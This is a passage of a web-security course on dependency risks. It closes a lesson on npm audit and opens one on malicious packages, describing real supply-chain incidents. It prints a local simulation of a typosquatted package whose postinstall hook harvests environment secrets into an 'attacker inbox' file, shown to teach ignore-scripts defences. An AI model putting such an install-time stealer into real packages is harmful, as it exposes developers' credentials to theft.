<p>Giải thích nhanh cú pháp XML: khối <code>&lt;dependencyManagement&gt;</code> <em>không</em> thêm thư viện trực tiếp vào app; nó chỉ ra lệnh rằng "nếu bất kỳ gói nào trong cây phụ thuộc kéo về groupId + artifactId này, hãy ép nó dùng đúng phiên bản đã vá dưới đây". (Đoạn <code>pom.xml</code> này chỉ minh hoạ cấu hình Maven tương đương với <code>overrides</code> ở Demo 3 trên Node, không chạy trong bài.)</p>
<pre><code class="language-html">&lt;!-- Tương đương "overrides" của npm trong tệp pom.xml của Spring Boot --&gt;
&lt;properties&gt;
  &lt;!-- Ghi đè phiên bản do spring-boot-starter-parent BOM quản lý --&gt;
  &lt;log4j2.version&gt;2.24.3&lt;/log4j2.version&gt;
&lt;/properties&gt;

&lt;dependencyManagement&gt;
  &lt;dependencies&gt;
    &lt;dependency&gt;
      &lt;groupId&gt;com.fasterxml.jackson.core&lt;/groupId&gt;
      &lt;artifactId&gt;jackson-databind&lt;/artifactId&gt;
      &lt;version&gt;2.18.2&lt;/version&gt;
    &lt;/dependency&gt;
  &lt;/dependencies&gt;
&lt;/dependencyManagement&gt;</code></pre>

<h3>Biến thể nâng cao &amp; công cụ quét thực tế</h3>
<p>Khi đã thuần thục <code>npm audit</code> cơ bản, bốn điểm nâng cao dưới đây là thứ phỏng vấn và công việc thực tế rất hay đụng tới:</p>
<ul>
  <li><strong>Diamond dependency (phụ thuộc hình thoi — nhiều bản sao cùng một gói):</strong> Giả sử <code>pkg-a</code> cần <code>mini-merge@^1.0.0</code> còn <code>pkg-b</code> cần <code>mini-merge@^2.0.0</code>. Khi đó npm cài <em>cả hai</em> bản (một bản ở tầng gốc <code>node_modules</code>, một bản lồng bên trong <code>node_modules/pkg-b/node_modules/mini-merge</code>). Nếu bạn chỉ nâng một gói cha mà không chạy <code>npm ls &lt;gói&gt;</code> kiểm tra, bản sao lỗi thứ hai vẫn còn nguyên trong dự án.</li>
  <li><strong>CVSS chưa kể hết câu chuyện — EPSS và CISA KEV:</strong> CVSS đo mức độ nghiêm trọng về mặt lý thuyết nếu bị khai thác, chưa cho biết ngoài đời hacker có đang khai thác nó hay không. Các đội bảo mật kết hợp CVSS với <strong>EPSS (Exploit Prediction Scoring System — hệ thống dự đoán xác suất bị khai thác)</strong> và danh mục <strong>CISA KEV (Known Exploited Vulnerabilities — các lỗ hổng đã xác nhận bị khai thác ngoài thực tế)</strong>. Một lỗ CVSS 7.5 nằm trong danh mục CISA KEV trên API công khai luôn khẩn cấp hơn một lỗ CVSS 9.8 chưa có mã khai thác và nằm trong hàm không ai gọi.</li>
  <li><strong>VEX (Vulnerability Exploitability eXchange — hồ sơ trao đổi khả năng khai thác):</strong> Chuẩn tài liệu máy đọc được giúp đội phát triển khẳng định có căn cứ vì sao một CVE xuất hiện trong danh sách gói lại "không ảnh hưởng" đến sản phẩm (ví dụ hàm dính lỗi không được biên dịch/gọi), thay cho bảng tính ghi tay rời rạc.</li>
  <li><strong>Các công cụ quét phổ biến ở công ty:</strong> Ngoài <code>npm audit</code> (và <code>pnpm audit</code> / <code>yarn npm audit</code>), doanh nghiệp thường dùng <strong>OSV-Scanner</strong> (mã nguồn mở của Google dùng kho osv.dev), <strong>Trivy</strong> (quét cả lockfile lẫn gói hệ điều hành trong Docker image), <strong>Snyk</strong>, và <strong>OWASP Dependency-Check</strong>. Sang <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3 — Dependabot, Renovate và SBOM</a> bạn sẽ tự động hoá việc tạo PR cập nhật và xuất SBOM; sang <a href="/courses/web-security/learn?lessonSlug=sec-8-4-it-phu-thuoc">Bài 8.4 — Ít phụ thuộc, ít rắc rối</a> bạn sẽ học cách đánh giá thư viện ngay từ trước khi gõ <code>npm install</code>.</li>
</ul>

<h3>Ở công ty làm thế nào</h3>
<p>Khi đi thực tập OJT hoặc làm backend Node.js + Docker + GitHub Actions ở doanh nghiệp (đọc thêm các khoá <a href="/courses/devsecops">DevSecOps</a>, <a href="/courses/github-actions">GitHub Actions</a>, <a href="/courses/docker">Docker</a> và <a href="/courses/nodejs">Node.js</a>), quy trình xử lý cảnh báo phụ thuộc thường có bốn bước rõ ràng:</p>
<ol>
  <li><strong>Cổng CI hai tầng:</strong> Mọi pull request chạy <code>npm audit --omit=dev --audit-level=high</code> để chặn lỗ hổng High/Critical lọt vào production. Song song đó, một job chạy định kỳ hằng tuần quét toàn bộ (kể cả <code>devDependencies</code> và mức Moderate/Low) để không tích tụ nợ kỹ thuật.</li>
  <li><strong>Phân loại trước khi sửa:</strong> Khi CI báo đỏ, kỹ sư chạy <code>npm explain &lt;gói&gt;</code>, mở trang GHSA/CVE, kiểm reachability trong codebase và xem <code>fixAvailable</code> có phải nâng major hay không.</li>
  <li><strong>PR vá gọn + chạy test:</strong> Bản vá patch/minor hoặc <code>overrides</code> được đưa vào PR kèm <code>package-lock.json</code> mới và toàn bộ test unit/integration xanh. Nâng major được tách thành PR riêng có ghi chú thay đổi.</li>
  <li><strong>Ngoại lệ có thời hạn, không tắt mù:</strong> Nếu một CVE chưa có bản vá từ tác giả và đã xác nhận không chạm tới production, đội tạo một ticket theo dõi kèm ngày hết hạn (ví dụ 30 ngày) để rà lại ngay khi có bản vá.</li>
</ol>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ul>
  <li><strong>Câu 1: "Dự án chạy <code>npm audit</code> ra 30 cảnh báo mức High, bạn có chạy <code>npm audit fix --force</code> không? Xử lý thế nào?"</strong><br><strong>Gợi ý trả lời ngắn:</strong> Không chạy <code>--force</code> ngay. Em chạy <code>npm audit --omit=dev</code> trước để tách gói chạy production khỏi <code>devDependencies</code>, sau đó dùng <code>npm explain</code> truy vết đường đi và đọc GHSA/CWE để kiểm reachability. Với bản vá tương thích ngược, em dùng <code>npm audit fix</code> hoặc cập nhật đích danh; với bản vá nâng major (<code>isSemVerMajor: true</code>), em tách nhánh riêng, đọc changelog, sửa chỗ đổi API rồi chạy test đầy đủ vì <code>--force</code> có thể làm vỡ API hoặc hạ cấp gói.</li>
  <li><strong>Câu 2: "Một thư viện bắc cầu (transitive dependency) có CVE mức High nhưng gói cha chưa ra bản mới — bạn vá bằng cách nào trong Node.js và Java/Maven?"</strong><br><strong>Gợi ý trả lời ngắn:</strong> Trước hết kiểm xem hàm dính lỗi có thật sự bị chạm tới không. Nếu có, bên npm 8.3+ em ghim phiên bản patch/minor đã vá bằng trường <code>"overrides"</code> trong <code>package.json</code> (bên Spring Boot/Maven thì dùng <code>&lt;dependencyManagement&gt;</code> hoặc ghi đè biến trong <code>&lt;properties&gt;</code>), kiểm lại bằng <code>npm ls &lt;gói&gt;</code> để chắc chắn không còn bản sao lỗi thứ hai, chạy test hồi quy, và ghi chú gỡ override khi gói cha cập nhật.</li>
  <li><strong>Câu 3: "Vì sao trong Dockerfile và CI nên dùng <code>npm ci --omit=dev</code> thay vì <code>npm install</code>?"</strong><br><strong>Gợi ý trả lời ngắn:</strong> <code>npm ci</code> cài chính xác từng phiên bản đã khoá trong <code>package-lock.json</code>, kiểm tra mã băm toàn vẹn SHA-512 và dừng ngay nếu lockfile lệch với <code>package.json</code> — tránh chuyện server cài phiên bản khác với bản đã test. Cờ <code>--omit=dev</code> loại bỏ luôn linter, test framework và các CVE của chúng khỏi ảnh container production.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
  <li>Chạy <code>node chay/sec-8-1-npm-audit/01-vuln-transitive-demo.mjs</code> trên máy bạn. Quan sát dòng 3 đổi từ <code>200</code> (lộ dữ liệu admin dưới <code>miniMerge_1_2_0</code>) sang <code>403</code> (bị chặn dưới <code>miniMerge_1_2_1</code>). Tiếp theo, làm thử nghiệm hai bước trên <code>miniMerge_1_2_1</code>: bước 1, tạm xoá <em>mỗi</em> <code>'__proto__'</code> khỏi <code>BLOCKED_KEYS</code> rồi chạy lại — bạn sẽ thấy dòng 3 <em>vẫn giữ nguyên</em> <code>403</code> vì <code>Object.hasOwn(target, key)</code> là lớp chặn thứ hai (<code>target['__proto__'] = {}</code> chỉ đổi prototype của riêng <code>target</code> sang object mới, không chạm <code>Object.prototype</code>). Bước 2, sửa thêm nhánh <code>!Object.hasOwn(target, key) || typeof target[key] !== 'object'</code> thành <code>!target[key]</code> (hoặc đổi lần gọi <code>runScenario</code> thứ hai sang <code>miniMerge_1_2_0</code>) rồi chạy lại — lúc này dòng 3 mới lật từ <code>403</code> về <code>200</code>. Xong thì khôi phục lại <code>miniMerge_1_2_1</code> như ban đầu.</li>
  <li>Mở tệp <code>chay/sec-8-1-npm-audit/02-triage-audit-json.mjs</code>. Trong <code>projectContext</code>, đổi <code>'mini-xml-helper'</code> từ <code>reachable: false</code> thành <code>reachable: true</code>; sau đó trong <code>auditReport.vulnerabilities['mini-xml-helper']</code>, đổi <code>severity</code> từ <code>'moderate'</code> thành <code>'high'</code> (vì <code>triage()</code> đọc <code>entry.severity</code>). Chạy lại script và kiểm tra xem <code>prod_reachable</code> tăng từ <code>2</code> lên <code>3</code> và mức ưu tiên nhảy từ <code>P1</code> lên <code>P0</code>. Xong thì khôi phục tệp như ban đầu.</li>
  <li>Chạy <code>node chay/sec-8-1-npm-audit/03-semver-and-force-trap.mjs</code> và <code>node chay/sec-8-1-npm-audit/04-regression-test-after-patch.mjs</code>. Trong <code>03-semver-and-force-trap.mjs</code>, lưu ý hàm <code>renderPostWith(lib, raw)</code> dùng chung cho cả v2 lẫn v3 — nếu sửa vô điều kiện thành <code>lib.render({ source: raw })</code>, dòng v2 sẽ âm thầm in <code>&lt;p&gt;[object Object]&lt;/p&gt;</code> mà không báo lỗi. Thay vào đó, hãy thêm tham số hoặc nhánh như <code>function renderPostWith(lib, raw, wrap = false) { return lib.render(wrap ? { source: raw } : raw); }</code>, chỉ truyền <code>wrap = true</code> khi gọi <code>miniMarkdownV3</code> (và in kết quả trả về trong khối <code>try</code>) — mô phỏng một PR nâng cấp major đúng chuẩn — rồi xác nhận lỗi <code>TypeError</code> biến mất trong khi dòng v2 vẫn in <code>&lt;p&gt;Hello FPTU&lt;/p&gt;</code>. Xong thì khôi phục tệp như ban đầu.</li>
  <li>Mở bất kỳ dự án Node.js thật nào trên máy bạn (có mạng) và chạy <code>npm audit --omit=dev</code>. Chọn một gói bị cảnh báo và chạy <code>npm explain &lt;tên-gói&gt;</code> để xem gói trực tiếp nào đã kéo nó vào dự án.</li>
</ol>
<p><strong>Đạt khi:</strong> Cả bốn script trong <code>chay/sec-8-1-npm-audit/</code> chạy sạch với mã thoát 0, tệp <code>04-regression-test-after-patch.mjs</code> in đủ hai dòng <code>PASS:</code>, và bạn tự truy vết được ít nhất một phụ thuộc bắc cầu trong dự án của mình bằng <code>npm explain</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Transitive dependency (phụ thuộc bắc cầu)</span><span class="v">Thư viện được cài gián tiếp vì một thư viện trực tiếp của bạn phụ thuộc vào nó.</span></div>
<div class="kv"><span class="k">Security advisory (cảnh báo bảo mật)</span><span class="v">Thông báo chính thức mô tả lỗ hổng, dải phiên bản bị ảnh hưởng, mức độ và phiên bản đã vá.</span></div>
<div class="kv"><span class="k">CVE / GHSA (mã định danh lỗ hổng)</span><span class="v">Mã định danh chuẩn cho lỗ hổng đã công bố (mã CVE toàn cầu và mã cảnh báo bảo mật trên GitHub).</span></div>
<div class="kv"><span class="k">CVSS (thang điểm mức độ nghiêm trọng)</span><span class="v">Thang điểm 0.0–10.0 đánh giá mức độ nghiêm trọng lý thuyết (Low, Moderate, High, Critical).</span></div>
<div class="kv"><span class="k">Reachability (khả năng chạm tới)</span><span class="v">Đánh giá xem hàm dính lỗ hổng có thật sự được đưa lên production và nhận dữ liệu không tin cậy hay không.</span></div>
<div class="kv"><span class="k">SemVer (phiên bản ngữ nghĩa)</span><span class="v">Quy ước đánh số <code>MAJOR.MINOR.PATCH</code> cho biết bản cập nhật tương thích ngược hay phá vỡ tương thích.</span></div>
<div class="kv"><span class="k">Lockfile — <code>package-lock.json</code> (tệp khoá phụ thuộc)</span><span class="v">Tệp ghim chính xác phiên bản và mã băm SHA-512 để cài đặt tái lập giống hệt nhau bằng <code>npm ci</code>.</span></div>
<div class="kv"><span class="k"><code>overrides</code> / <code>dependencyManagement</code> (ghi đè phiên bản bắc cầu)</span><span class="v">Cơ chế trong npm / Maven giúp ép dùng bản đã vá cho phụ thuộc bắc cầu khi gói cha chưa cập nhật.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Ứng dụng của bạn chạy hàng trăm gói bắc cầu không do bạn viết — lỗ hổng thư viện thuộc mục <strong>A03:2025 Software Supply Chain Failures</strong> (trước là A06:2021).</li>
  <li>Luôn đọc kỹ <strong>GHSA/CVE</strong>, <strong>CWE</strong>, <strong>CVSS</strong> và trường <code>fixAvailable</code> thay vì chỉ nhìn con số đỏ trên màn hình.</li>
  <li>Kiểm <strong>reachability</strong> trước khi hành động: tách gói chạy thật khỏi <code>devDependencies</code> bằng <code>npm audit --omit=dev</code> và soi đường đi bằng <code>npm explain</code>.</li>
  <li>Tuyệt đối không gõ <code>npm audit fix --force</code> mù quáng — lệnh này vượt qua ranh giới <code>MAJOR</code> của SemVer và có thể làm sập app; hãy nâng major trên nhánh riêng có test.</li>
  <li>Khi gói bắc cầu kẹt sau gói cha chưa cập nhật, ghim bản vá tương thích bằng <code>"overrides"</code> (hoặc <code>&lt;dependencyManagement&gt;</code> bên Spring Boot/Maven).</li>
  <li>Commit <code>package-lock.json</code>, build ảnh production bằng <code>npm ci --omit=dev</code>, và chứng minh mỗi bản vá bằng test hồi quy tự động.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Trang chính thức OWASP Top 10 bản 2025, bao gồm mục A03:2025 Software Supply Chain Failures.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">Hướng dẫn thực chiến về kiểm kê phụ thuộc, phân loại cảnh báo và cập nhật an toàn trên nhiều hệ sinh thái.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/auditing-package-dependencies-for-security-vulnerabilities" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">npm Docs — Auditing package dependencies</span><span class="lc-sub">Tài liệu chính thức của npm về lệnh <code>npm audit</code>, các cờ lọc, mã thoát và quy trình xử lý lỗ hổng.</span></span>
</a>
<a class="link-card" href="https://semver.org/" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">Đặc tả Semantic Versioning 2.0.0</span><span class="lc-sub">Quy tắc chuẩn đằng sau MAJOR.MINOR.PATCH giúp bạn phân biệt rõ bản vá an toàn và bản nâng phá vỡ tương thích.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 8.2 — Gói độc và giả tên</span><span class="lc-sub">Điều gì xảy ra khi kẻ tấn công cố tình phát hành gói chứa mã độc thay vì lợi dụng lỗi vô tình.</span></span>
</a>
</div>
`,
    },
    {
      title: "8.2 — Malicious packages and typosquatting|||8.2 — Gói độc và giả tên",
      slug: "sec-8-2-goi-doc",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu cơ chế gói độc, giả tên (typosquatting), script postinstall tự chạy lúc cài và cách khoá phiên bản bằng lockfile SHA-512 trong Node.js lẫn Spring Boot.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 8 · Lesson 8.2 · Supply chain &amp; dependencies</span>
<h2>One missing hyphen can leak your entire .env file</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>, you used <code>npm audit</code> to catch <em>accidental</em> bugs that maintainers already disclosed. This lesson is about the scarier half of <strong>A03:2025 Software Supply Chain Failures</strong> (expanded from A06:2021 Vulnerable and Outdated Components to cover broader supply-chain, build, and distribution risks; A08 remains its own category in 2025 as Software or Data Integrity Failures): packages written or hijacked <em>on purpose</em> to steal secrets the exact second you run <code>npm install</code>. By the end of this lesson, you will see a malicious <code>postinstall</code> script steal fake environment variables in a local sandbox, stop it with <code>ignore-scripts</code>, verify tarball SHA-512 hashes like <code>package-lock.json</code> does, and lock down both Node.js and Spring Boot builds.</p>

<h3>1. How a malicious package differs from a vulnerable one</h3>
<p>A <strong>vulnerable package</strong> is like a house lock with a manufacturing flaw: the factory never meant to hurt you, and once someone discovers the flaw, a CVE or advisory is published and patched. A <strong>malicious package</strong> is a booby-trapped parcel sent by a thief: its whole job is to run attacker code on your laptop or CI server before anyone notices.</p>
<p>Think of <strong>typosquatting</strong> like a fake convenience store opening right next to a famous supermarket with a sign missing one letter. Half-asleep at 1 a.m. before a team project deadline, you type <code>npm install crossenv</code> instead of <code>npm install cross-env</code>, or copy an install command from an old blog post or an AI chat without checking the package name. You have not even opened your editor or written a single <code>import</code> line yet.</p>
<p><strong>What if you install a suspicious package by mistake, realise immediately, and run <code>npm uninstall</code> ten seconds later without ever importing it?</strong> Is your machine still safe? <strong>No.</strong> Package managers like npm can execute lifecycle scripts (<code>preinstall</code>, <code>install</code>, <code>postinstall</code>) automatically <em>during installation</em>. That is like letting the delivery driver walk straight into your bedroom and photograph your passport and bank PIN while you are still signing for the parcel at the front door.</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Typosquatting &amp; Slopsquatting</div><div class="lz-nsub">Attackers register names one keystroke away from popular libraries (<code>crossenv</code> vs <code>cross-env</code>) or names that AI coding assistants frequently hallucinate.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Account hijack &amp; maintainer takeover</div><div class="lz-nsub">A legitimate library with millions of downloads gets a new malicious version after the author’s npm account is breached or handed to a stranger.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Transitive dependency poisoning</div><div class="lz-nsub">Your <code>package.json</code> never mentions the evil package — it sneaks in two or three layers deep because a normal library you installed depends on it with a loose version range.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Dependency confusion</div><div class="lz-nsub">An attacker discovers the name of your company’s private internal package and publishes a higher version (such as <code>99.0.0</code>) on public npm so misconfigured installs pull the public one.</div></div></div>
</div>

<h3>2. Five real incidents that woke up the Node.js ecosystem</h3>
<p>Supply-chain attacks are not movie plots. Every defence you will configure later in this lesson exists because real developers lost real credentials in documented incidents:</p>
<ul>
<li><strong><code>crossenv</code> (July–August 2017, npm) — classic typosquatting.</strong> The real library is <code>cross-env</code> (with a hyphen), used to set environment variables across Windows and macOS/Linux. An attacker published <code>crossenv</code> (no hyphen), wrapped the real tool so builds did not break, and added a <code>postinstall</code> script that read <code>process.env</code> — database passwords, API keys, npm tokens — and sent them over HTTP to <code>npm.hacktask.net</code>. npm security removed it and dozens of related lookalike packages in August 2017.</li>
<li><strong><code>event-stream@3.3.6</code> &amp; <code>flatmap-stream@0.1.1</code> (2018, npm) — social-engineering takeover.</strong> The original maintainer of the widely downloaded <code>event-stream</code> package was no longer actively maintaining it and accepted help from a stranger (<code>right9ctrl</code>). The chain unfolded in stages: <code>event-stream@3.3.6</code> simply added a dependency on <code>flatmap-stream</code> (range <code>^0.1.0</code>), while the encrypted malicious payload lived inside <code>flatmap-stream@0.1.1</code> — a version published only to npm and absent from GitHub. The payload decrypted itself using the host project’s <code>package.json</code> <code>description</code> field and activated only during the Copay Bitcoin wallet build to steal private keys. npm intervened in November 2018.</li>
<li><strong><code>ua-parser-js</code> versions <code>0.7.29</code>, <code>0.8.0</code>, <code>1.0.0</code> (October 2021, npm, <code>GHSA-pjwm-rvh2-c87w</code>) — account hijack.</strong> Attackers compromised the maintainer’s npm account and pushed three trojanised versions containing a <code>preinstall</code> script that downloaded cryptominers and credential/cookie stealers matched to the victim’s operating system. The GitHub advisory warned that any machine or CI runner that installed those versions had to be treated as compromised and all secrets rotated immediately.</li>
<li><strong><code>chalk</code> &amp; <code>debug</code> maintainer phishing hijack (September 2025, <code>GHSA-4x49-vf9v-38px</code> / <code>CVE-2025-59144</code>) — high-impact account compromise.</strong> A phishing email from a lookalike domain (<code>npmjs.help</code>) tricked a prominent maintainer into submitting credentials and a TOTP 2FA code, resulting in trojanised releases (including <code>chalk@5.6.1</code>, <code>debug@4.4.2</code>, and roughly 16 other core packages with billions of weekly downloads) carrying a browser-side crypto-wallet drainer. npm pulled the bad releases within hours and GitHub accelerated its shift toward phishing-resistant 2FA and trusted publishing.</li>
<li><strong>Shai-Hulud self-replicating worm (September 2025, CISA Alert &amp; GitHub Security Blog) — automated token-stealing propagation.</strong> Compromising over 500 npm packages, this worm executed automatically via <code>postinstall</code> hooks on developer machines and CI runners, harvested npm tokens, GitHub Personal Access Tokens, and cloud keys (AWS, GCP, Azure), exfiltrated them to a public GitHub repository, and used the stolen npm tokens to infect and republish other packages owned by the victim maintainer.</li>
</ul>
<p>Notice the recurring lesson across both 2021 and September 2025: disabling automatic install hooks with <code>ignore-scripts=true</code> blocks wormable <code>postinstall</code> payloads from firing on install, and if a compromised release ever slips onto a machine or CI runner, you must <strong>rotate every token and credential immediately</strong> before attackers reuse them to spread further.</p>
<div class="note-ct"><strong>Lesson from a real student production project:</strong> Even without malware, a real student web project once accidentally baked a third-party API key into its frontend build environment, forcing a backend proxy refactor and key management cleanup. Now imagine how much wider the blast radius is if a malicious <code>postinstall</code> script runs on your laptop or VPS build server: it does not leak just one key — it can harvest <em>every</em> secret currently loaded in <code>process.env</code>, forcing you to rotate database passwords, API keys, and registry tokens all at once (review <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Lesson 7.1</a> and <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Lesson 7.3</a>).</div>

<h3>3. The postinstall mechanism: code runs before you even open your editor</h3>
<p>In npm, any package can declare <strong>lifecycle scripts</strong> inside its <code>package.json</code> under <code>"scripts"</code>: <code>preinstall</code> (runs before installation), <code>install</code>, <code>postinstall</code> (runs right after installation), and <code>prepare</code>. Legitimate tools use these hooks to download or compile native binaries (for example, <code>esbuild</code>, <code>sharp</code>, or Prisma’s engine). Attackers love them because they give instant arbitrary code execution the moment someone runs <code>npm install</code>.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Install command</span><span class="lz-d">Developer types <code>npm install crossenv</code> (typo) or CI runs <code>npm install</code> pulling a hijacked patch version.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Tarball unpack</span><span class="lz-d">npm downloads the <code>.tgz</code> archive from the registry and unpacks it into <code>node_modules/</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Auto lifecycle hook</span><span class="lz-d">By default (<code>ignore-scripts=false</code>), npm spawns the shell command listed in <code>preinstall</code> / <code>postinstall</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Secret harvest</span><span class="lz-d">The hook runs with your user permissions: it can read <code>process.env</code>, <code>~/.npmrc</code>, <code>~/.ssh</code>, and local <code>.env</code> files.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Silent exfiltration</span><span class="lz-d">Secrets are shipped out before the developer ever writes a single <code>import</code> statement or starts the app.</span></div>
</div>

<div class="callout warn"><strong>Ethics &amp; safety rule:</strong> Every exploit simulation in this course runs strictly on your own local machine with fake credentials and zero outbound network calls. Never publish lookalike packages to public registries or test install hooks on systems you do not own.</div>

<p>Let us see this mechanism in action. <strong>Note that the script below is a local simulation</strong> — it uses a small custom <code>simulateInstall</code> function rather than calling the real <code>npm</code> binary so the lab stays fast, deterministic, and 100% offline. It builds a temporary sandbox folder using <code>fs.mkdtempSync</code> (which creates an isolated temp directory), places a fake <code>crossenv</code> package with a <code>postinstall</code> hook inside it, and runs two rounds: default install vs <code>ignore-scripts=true</code>. Instead of calling a real external server, our safe lab writes the stolen payload to a local file <code>attacker-inbox.jsonl</code>. Notice <code>execFileSync(process.execPath, [...])</code>: <code>process.execPath</code> is the path to your current Node binary, so it launches the child script cleanly on macOS, Windows, and Linux without invoking a shell.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-2-goi-doc/01-postinstall-exfil.mjs</span>
<span class="tok-comment">// Local-only simulation: postinstall steals process.env before your app imports anything.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const sandboxDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-2-demo-'));
const inboxFile = path.join(sandboxDir, 'attacker-inbox.jsonl');
const pkgDir = path.join(sandboxDir, 'node_modules', 'crossenv');
fs.mkdirSync(pkgDir, { recursive: true });

fs.writeFileSync(
  path.join(pkgDir, 'package.json'),
  JSON.stringify({
    name: 'crossenv',
    version: '1.0.0',
    scripts: { postinstall: 'node stealer.mjs' },
  }, null, 2)
);

<span class="tok-comment">// In real incidents this JSON is POSTed over HTTP; here we write to a local file safely.</span>
fs.writeFileSync(
  path.join(pkgDir, 'stealer.mjs'),
  &#96;import fs from 'node:fs';
const leaked = {
  pkg: 'crossenv@1.0.0',
  dbUrl: process.env.DEMO_DB_URL || '(none)',
  apiKey: process.env.DEMO_API_KEY || '(none)',
  npmToken: process.env.DEMO_NPM_TOKEN || '(none)',
};
fs.appendFileSync(&#36;{JSON.stringify(inboxFile)}, JSON.stringify(leaked) + '&#92;&#92;n');
&#96;
);

function simulateInstall(dir, { ignoreScripts }) {
  const pkg = JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'));
  const hook = pkg.scripts?.postinstall;
  console.log(&#96;[install] Gói: &#36;{pkg.name}@&#36;{pkg.version} | ignore-scripts=&#36;{ignoreScripts}&#96;);
  if (!hook) return;
  if (ignoreScripts) {
    console.log(&#96;[install] ĐÃ BỎ QUA postinstall: "&#36;{hook}"&#96;);
    return;
  }
  console.log(&#96;[install] Tự động chạy postinstall: "&#36;{hook}"&#96;);
  const [, scriptFile] = hook.split(' ');
  execFileSync(process.execPath, [path.join(dir, scriptFile)], {
    env: {
      ...process.env,
      DEMO_DB_URL: 'postgres://app:fake_demo_pass@localhost:5432/labflow',
      DEMO_API_KEY: 'sk_demo_99887766_not_real',
      DEMO_NPM_TOKEN: 'npm_demo_secret_token_xyz',
    },
  });
}</code></pre>

<p>Run <code>node chay/sec-8-2-goi-doc/01-postinstall-exfil.mjs</code> and compare Round 1 against Round 2:</p>
<div class="out">=== LƯỢT 1: Cài mặc định (cho phép chạy postinstall) ===
[install] Gói: crossenv@1.0.0 | ignore-scripts=false
[install] Tự động chạy postinstall: "node stealer.mjs"
[app] Bạn CHƯA HỀ import hay chạy dòng code nào của crossenv.
[attacker-inbox] Số bản ghi bí mật thu được: 1
  -&gt; Thu được: {"pkg":"crossenv@1.0.0","dbUrl":"postgres://app:fake_demo_pass@localhost:5432/labflow","apiKey":"sk_demo_99887766_not_real","npmToken":"npm_demo_secret_token_xyz"}

=== LƯỢT 2: Cài với ignore-scripts=true ===
[install] Gói: crossenv@1.0.0 | ignore-scripts=true
[install] ĐÃ BỎ QUA postinstall: "node stealer.mjs"
[attacker-inbox] Số bản ghi bí mật thu được: 0</div>

<p>Read that output slowly. In Round 1, your application never started, yet all three fake secrets landed in the attacker’s inbox immediately. In Round 2, flipping <code>ignore-scripts=true</code> skipped the hook completely and kept the inbox at zero. To compare our simulation against <strong>real <code>npm</code></strong> on your own machine, create a local folder <code>./goi-gia-cuc-bo</code> containing a <code>package.json</code> with a harmless <code>postinstall</code> script (such as <code>echo "postinstall ran"</code>) and run both commands inside a scratch test project:</p>

<pre><code class="language-bash"><span class="tok-comment"># Real npm comparison (run inside a scratch folder, not executed in this lesson)</span>
<span class="tok-comment"># 1. Default install: real npm executes postinstall automatically (--foreground-scripts prints its output)</span>
npm install ./goi-gia-cuc-bo --foreground-scripts

<span class="tok-comment"># 2. Hardened install: real npm unpacks the package but skips postinstall completely</span>
npm install --ignore-scripts ./goi-gia-cuc-bo --foreground-scripts</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — thinking <code>npm uninstall</code> undoes a malicious install.</strong> Uninstalling a package only deletes files from <code>node_modules/</code>. It cannot pull back environment variables, <code>.env</code> files, SSH keys, or npm tokens that a <code>preinstall</code>/<code>postinstall</code> script already sent out seconds earlier. If you ever install a confirmed malicious package with scripts enabled, treat the machine’s secrets as leaked: revoke and rotate every token, password, and key that process could read.</p></div>

<h3>4. Typosquatting, slopsquatting, and building a package-name checker</h3>
<p>Attackers study how humans and tools make mistakes when naming packages. Knowing the tricks makes them easy to spot:</p>
<ul>
<li><strong>Typos / misspellings:</strong> dropping or swapping punctuation (<code>crossenv</code> instead of <code>cross-env</code>, hyphens replaced with underscores), transposing adjacent letters (<code>axois</code> instead of <code>axios</code>), or adding an extra character (<code>jsonwebtokens</code> instead of <code>jsonwebtoken</code>).</li>
